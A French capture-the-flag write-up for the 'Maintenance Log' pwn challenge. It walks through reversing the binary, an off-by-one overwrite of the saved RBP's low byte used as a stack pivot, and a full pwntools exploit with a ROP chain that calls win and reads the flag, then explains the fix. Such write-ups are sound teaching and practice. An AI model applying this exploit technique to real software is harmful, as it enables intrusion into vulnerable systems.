---
title: "CSSCTF 2026 : Maintenance Log (Pwn)"
description: "Un off-by-one sur le RBP sauvegardé transformé en stack pivot."
date: 2026-10-22 11:30:00 +0000
categories: [Writeups, CSSCTF 2026]
hidden: true
tags: [ctf, cssctf, pwn, off-by-one, stack-pivot, ret2win]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [CSSCTF 2026](https://ctf.cybersecurity.sydney/) |
| **Catégorie** | Pwn / Exploitation de binaire |
| **Difficulté** | Facile-Moyen |
| **Connexion** | `nc 34.116.80.78 7312` |
| **Fichiers** | `sector01_handout.zip` |
| **Flag** | non conservé (lu sur le serveur distant) |
| **Résolu par** | **5KY11D01** |

---

![Maintenance Log : aperçu](/assets/img/posts/cssctf/cssctf-maintenance-log-01-brief.svg){: .shadow .rounded-10 }


## 1. Présentation du challenge

On nous fournit un fichier `sector01_handout.zip` contenant :

```
public/
├── chall          # Binaire ELF 64-bit
├── Dockerfile
└── flag.txt       # Flag factice (CSSCTF{definetely_not_flag})
```

Le service distant écoute sur `34.116.80.78:7312`.

Le Dockerfile montre que le binaire est lancé via `socat` sous un utilisateur non-privilégié (`ctf`).

---

## 2. Analyse du binaire

### 2.1 Informations générales

```bash
$ file chall
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped

$ checksec --file=chall
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH  No Symbols	No
```

**Points importants :**
- **No PIE**  les adresses du code sont fixes
- **NX**  pas d’exécution de shellcode sur la stack
- **Canary** présent, mais **uniquement** dans certaines fonctions
- **Partial RELRO**
- Binaire **strippé**

### 2.2 Strings intéressantes

```bash
$ strings chall | grep -E 'flag|Access|token|Report|Tagging|Sector'
[+] Access Granted! Here is your flag:
flag.txt
[-] flag.txt missing on server.
[-] Authentication token mismatch.
Tagging operator:
[*] Report buffer allocated at: %p
Enter report summary:
[*] Processing report...
=== Sector 01: Maintenance Log Terminal ===
[*] Log finalized. Exiting.
```

On voit clairement une fonction « win » qui lit et affiche le flag si deux tokens d’authentification sont corrects.

### 2.3 Analyse des fonctions

#### Fonction `main` (`0x401419`)

```c
void main() {
    setup();                          // setvbuf sur stdin/stdout/stderr
    puts("=== Sector 01: Maintenance Log Terminal ===");
    report();                         // fonction vulnérable
    puts("[*] Log finalized. Exiting.");
}
```

#### Fonction `report` (`0x40139a`)

```c
void report() {
    char buf[0x50];
    memset(buf, 0, 0x50);

    printf("[*] Report buffer allocated at: %p\n", buf);  // LEAK
    printf("Enter report summary: ");
    read(0, buf, 0x50);               // lecture exacte, pas d’overflow

    tagging();                        // appelle la fonction vulnérable

    puts("[*] Processing report...");
}
```

**Points clés :**
- Buffer de **0x50** octets
- **Leak** de l’adresse du buffer via `%p`
- `read` exact  pas d’overflow ici
- **Pas de canary** dans cette fonction

#### Fonction `tagging` (`0x401348`)

```c
void tagging() {
    char buf[0x20];
    memset(buf, 0, 0x20);

    printf("Tagging operator: ");
    size_t size = 0x21;
    read(0, buf, size);               // OFF-BY-ONE !
}
```

**Vulnérabilité :**
- Buffer de **0x20** octets
- `read(0, buf, 0x21)`  **off-by-one**
- Le byte supplémentaire écrase le **LSB du saved RBP**
- **Aucun canary** dans cette fonction

#### Fonction `win` (`0x401268`)

```c
void win(int a, int b) {
    if (a != 0xdeadbeef || b != 0xcafebabe) {
        puts("[-] Authentication token mismatch.");
        return;
    }

    puts("[+] Access Granted! Here is your flag:");
    FILE *f = fopen("flag.txt", "r");
    if (!f) {
        puts("[-] flag.txt missing on server.");
        exit(1);
    }

    char flag[0x40];
    fgets(flag, 0x40, f);
    puts(flag);
    fclose(f);
    exit(0);
}
```

Pour appeler `win` correctement, il faut :
- `edi = 0xdeadbeef`
- `esi = 0xcafebabe`

---

## 3. Analyse de la vulnérabilité

### 3.1 Layout de la stack dans `tagging`

```
Haute adresse
+------------------+
|  ret addr        |   rbp+8
+------------------+
|  saved RBP       |   rbp     (RBP de report)
+------------------+
|  ...             |
|  buf[0x20]       |   rbp-0x20
+------------------+
Basse adresse
```

Le `read(0, buf, 0x21)` écrit :
- 0x20 octets dans `buf`
- **1 octet** dans le **LSB du saved RBP**

### 3.2 Conséquence de l’off-by-one

Quand `tagging` fait `leave ; ret` :
1. `mov rsp, rbp`
2. `pop rbp`  **RBP de report** est modifié (seul le LSB change)
3. `ret`  retourne normalement dans `report`

Ensuite, dans `report` :
```asm
leave          ; mov rsp, rbp  (rbp = valeur modifiée)
               ; pop rbp
ret            ; saute vers l’adresse contrôlée
```

En contrôlant le LSB du RBP de `report`, on peut faire pointer `rsp` **à l’intérieur de notre buffer** (dont on a leaké l’adresse).

C’est un **stack pivot** via partial RBP overwrite.

---

## 4. Stratégie d’exploitation

### 4.1 Objectif

1. Récupérer le leak du buffer `report`
2. Construire un payload dans ce buffer contenant :
   - Un faux saved RBP
   - Une chaîne ROP
3. Overwriter le LSB du RBP pour pointer vers notre faux frame
4. Au `leave ; ret` de `report`, on bascule sur notre ROP
5. La ROP set `rdi` et `rsi` puis appelle `win`

### 4.2 Gadgets disponibles (No PIE)

```
0x40124d : pop rdi ; ret
0x40124f : pop rsi ; ret
0x401268 : win
```

### 4.3 Construction du payload

On choisit de faire pointer le nouveau RBP vers `leak + 0x20` :

```
Offset dans le buffer report :
0x00 ~ 0x1f : padding ("A"*0x20)
0x20        : fake saved RBP (8 octets, n’importe quoi)
0x28        : pop rdi ; ret
0x30        : 0xdeadbeef
0x38        : pop rsi ; ret
0x40        : 0xcafebabe
0x48        : win
```

Le LSB à envoyer dans `tagging` est simplement `(leak + 0x20) & 0xff`.

---

## 5. Exploit final

```python
#!/usr/bin/env python3
from pwn import *

HOST = "34.116.80.78"
PORT = 7312

def exploit():
    io = remote(HOST, PORT)

    # 1. Leak de l'adresse du buffer
    io.recvuntil(b"allocated at: ")
    leak = int(io.recvline().strip(), 16)
    log.success(f"Buffer leak = {hex(leak)}")

    # 2. Calcul du LSB pour le pivot
    target = leak + 0x20
    lsb = target & 0xff
    log.info(f"Target RBP = {hex(target)} | LSB = {hex(lsb)}")

    # 3. Construction de la ROP
    rop  = p64(0x40124d)        # pop rdi ; ret
    rop += p64(0xdeadbeef)
    rop += p64(0x40124f)        # pop rsi ; ret
    rop += p64(0xcafebabe)
    rop += p64(0x401268)        # win

    # 4. Payload du premier read (report)
    payload  = b"A" * 0x20
    payload += p64(0)           # fake saved RBP
    payload += rop
    payload  = payload.ljust(0x50, b"B")

    io.recvuntil(b"summary: ")
    io.send(payload)

    # 5. Off-by-one (tagging)
    io.recvuntil(b"operator: ")
    io.send(b"C" * 0x20 + bytes([lsb]))

    # 6. Récupération du flag
    print(io.recvall(timeout=3).decode(errors="ignore"))
    io.close()

if __name__ == "__main__":
    exploit()
```

### Exécution

```bash
$ python3 exploit.py
[+] Opening connection to 34.116.80.78 on port 7312: Done
[+] Buffer leak = 0x7ffdxxxxxxxxxxxx
[*] Target RBP = 0x7ffdxxxxxxxxxxxx | LSB = 0xx
[+] Access Granted! Here is your flag:
CSSCTF{...}
```

---

## 6. Points techniques importants

### 6.1 Pourquoi le LSB suffit ?

Le RBP original de `report` vaut `leak + 0x50`.
En ne modifiant que le LSB, on reste dans la même page mémoire (les 56 bits de poids fort restent identiques). On peut donc pointer n’importe où dans les 256 octets autour de l’adresse originale, ce qui inclut tout notre buffer.

### 6.2 Alignement de la stack

Lors du `leave ; ret` de `report` :
- `rsp` devient `target` (aligné ou non selon le leak)
- Après `pop rbp ; ret`, `rsp` est à `target + 0x10`

Selon la parité du leak, l’alignement 16 octets peut être incorrect pour l’ABI System V.
Dans la pratique, la fonction `win` n’utilise pas d’instructions SSE/AVX alignées, donc l’alignement n’est pas critique ici.

### 6.3 Absence de canary dans les fonctions critiques

Les canaries ne sont présents que dans :
- `main`
- la fonction de setup
- `win`

Les deux fonctions que nous contrôlons (`report` et `tagging`) n’en ont **pas**, ce qui rend l’off-by-one exploitable sans bypass de canary.

---

## 7. Résumé de la chaîne d’exploitation

```
1. Leak de l’adresse du buffer report          (printf %p)
2. Construction d’un faux frame + ROP dans ce buffer
3. Off-by-one dans tagging  partial overwrite du RBP de report
4. leave ; ret de report  stack pivot
5. ROP : pop rdi / pop rsi / win
6. win lit et affiche le flag
```

---

## 8. Flag

```
CSSCTF{...}    flag récupéré sur le serveur distant
```

## La logique du challenge

La faille est un off-by-one dans la fonction `tagging` : un `read` d'un octet de trop écrase le LSB du RBP sauvegardé. Comme cette fonction et `report` n'ont pas de canary et que le binaire est en No PIE, cet unique octet suffit à détourner l'exécution.

Le chemin jusqu'au flag : fuiter l'adresse du buffer de `report` via `%p`, écrire une fausse frame et une chaîne ROP dans ce buffer, puis, en modifiant le LSB du RBP, faire pivoter la pile (stack pivot) dans notre buffer au `leave ; ret`. La ROP place `rdi = 0xdeadbeef` et `rsi = 0xcafebabe` puis appelle `win`, qui lit et affiche le flag.

## Comment corriger la faille

La correction est directe : supprimer l'off-by-one en lisant au plus la taille du buffer (`read(0, buf, 0x20)` et non `0x21`). En défense en profondeur, il faut compiler avec les protections activées partout : stack canaries sur toutes les fonctions, PIE complet et Full RELRO, pour qu'un octet débordé ne suffise plus à prendre le contrôle du flux et que les adresses ne soient pas fixes.

## Résumé par phases

1. **Recon** : extraire le handout, repérer le service distant et les protections (No PIE, NX, canary partiel).
2. **Reverse** : analyser `main`, `report`, `tagging` et `win`, repérer le leak `%p` et l'off-by-one.
3. **Analyse** : comprendre l'écrasement du LSB du RBP et le stack pivot.
4. **Exploitation** : construire la ROP (`rdi`, `rsi`, `win`) dans le buffer fuité.
5. **Flag** : déclencher `win` sur le service distant et récupérer le flag.


![Maintenance Log : exécution](/assets/img/posts/cssctf/cssctf-maintenance-log-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
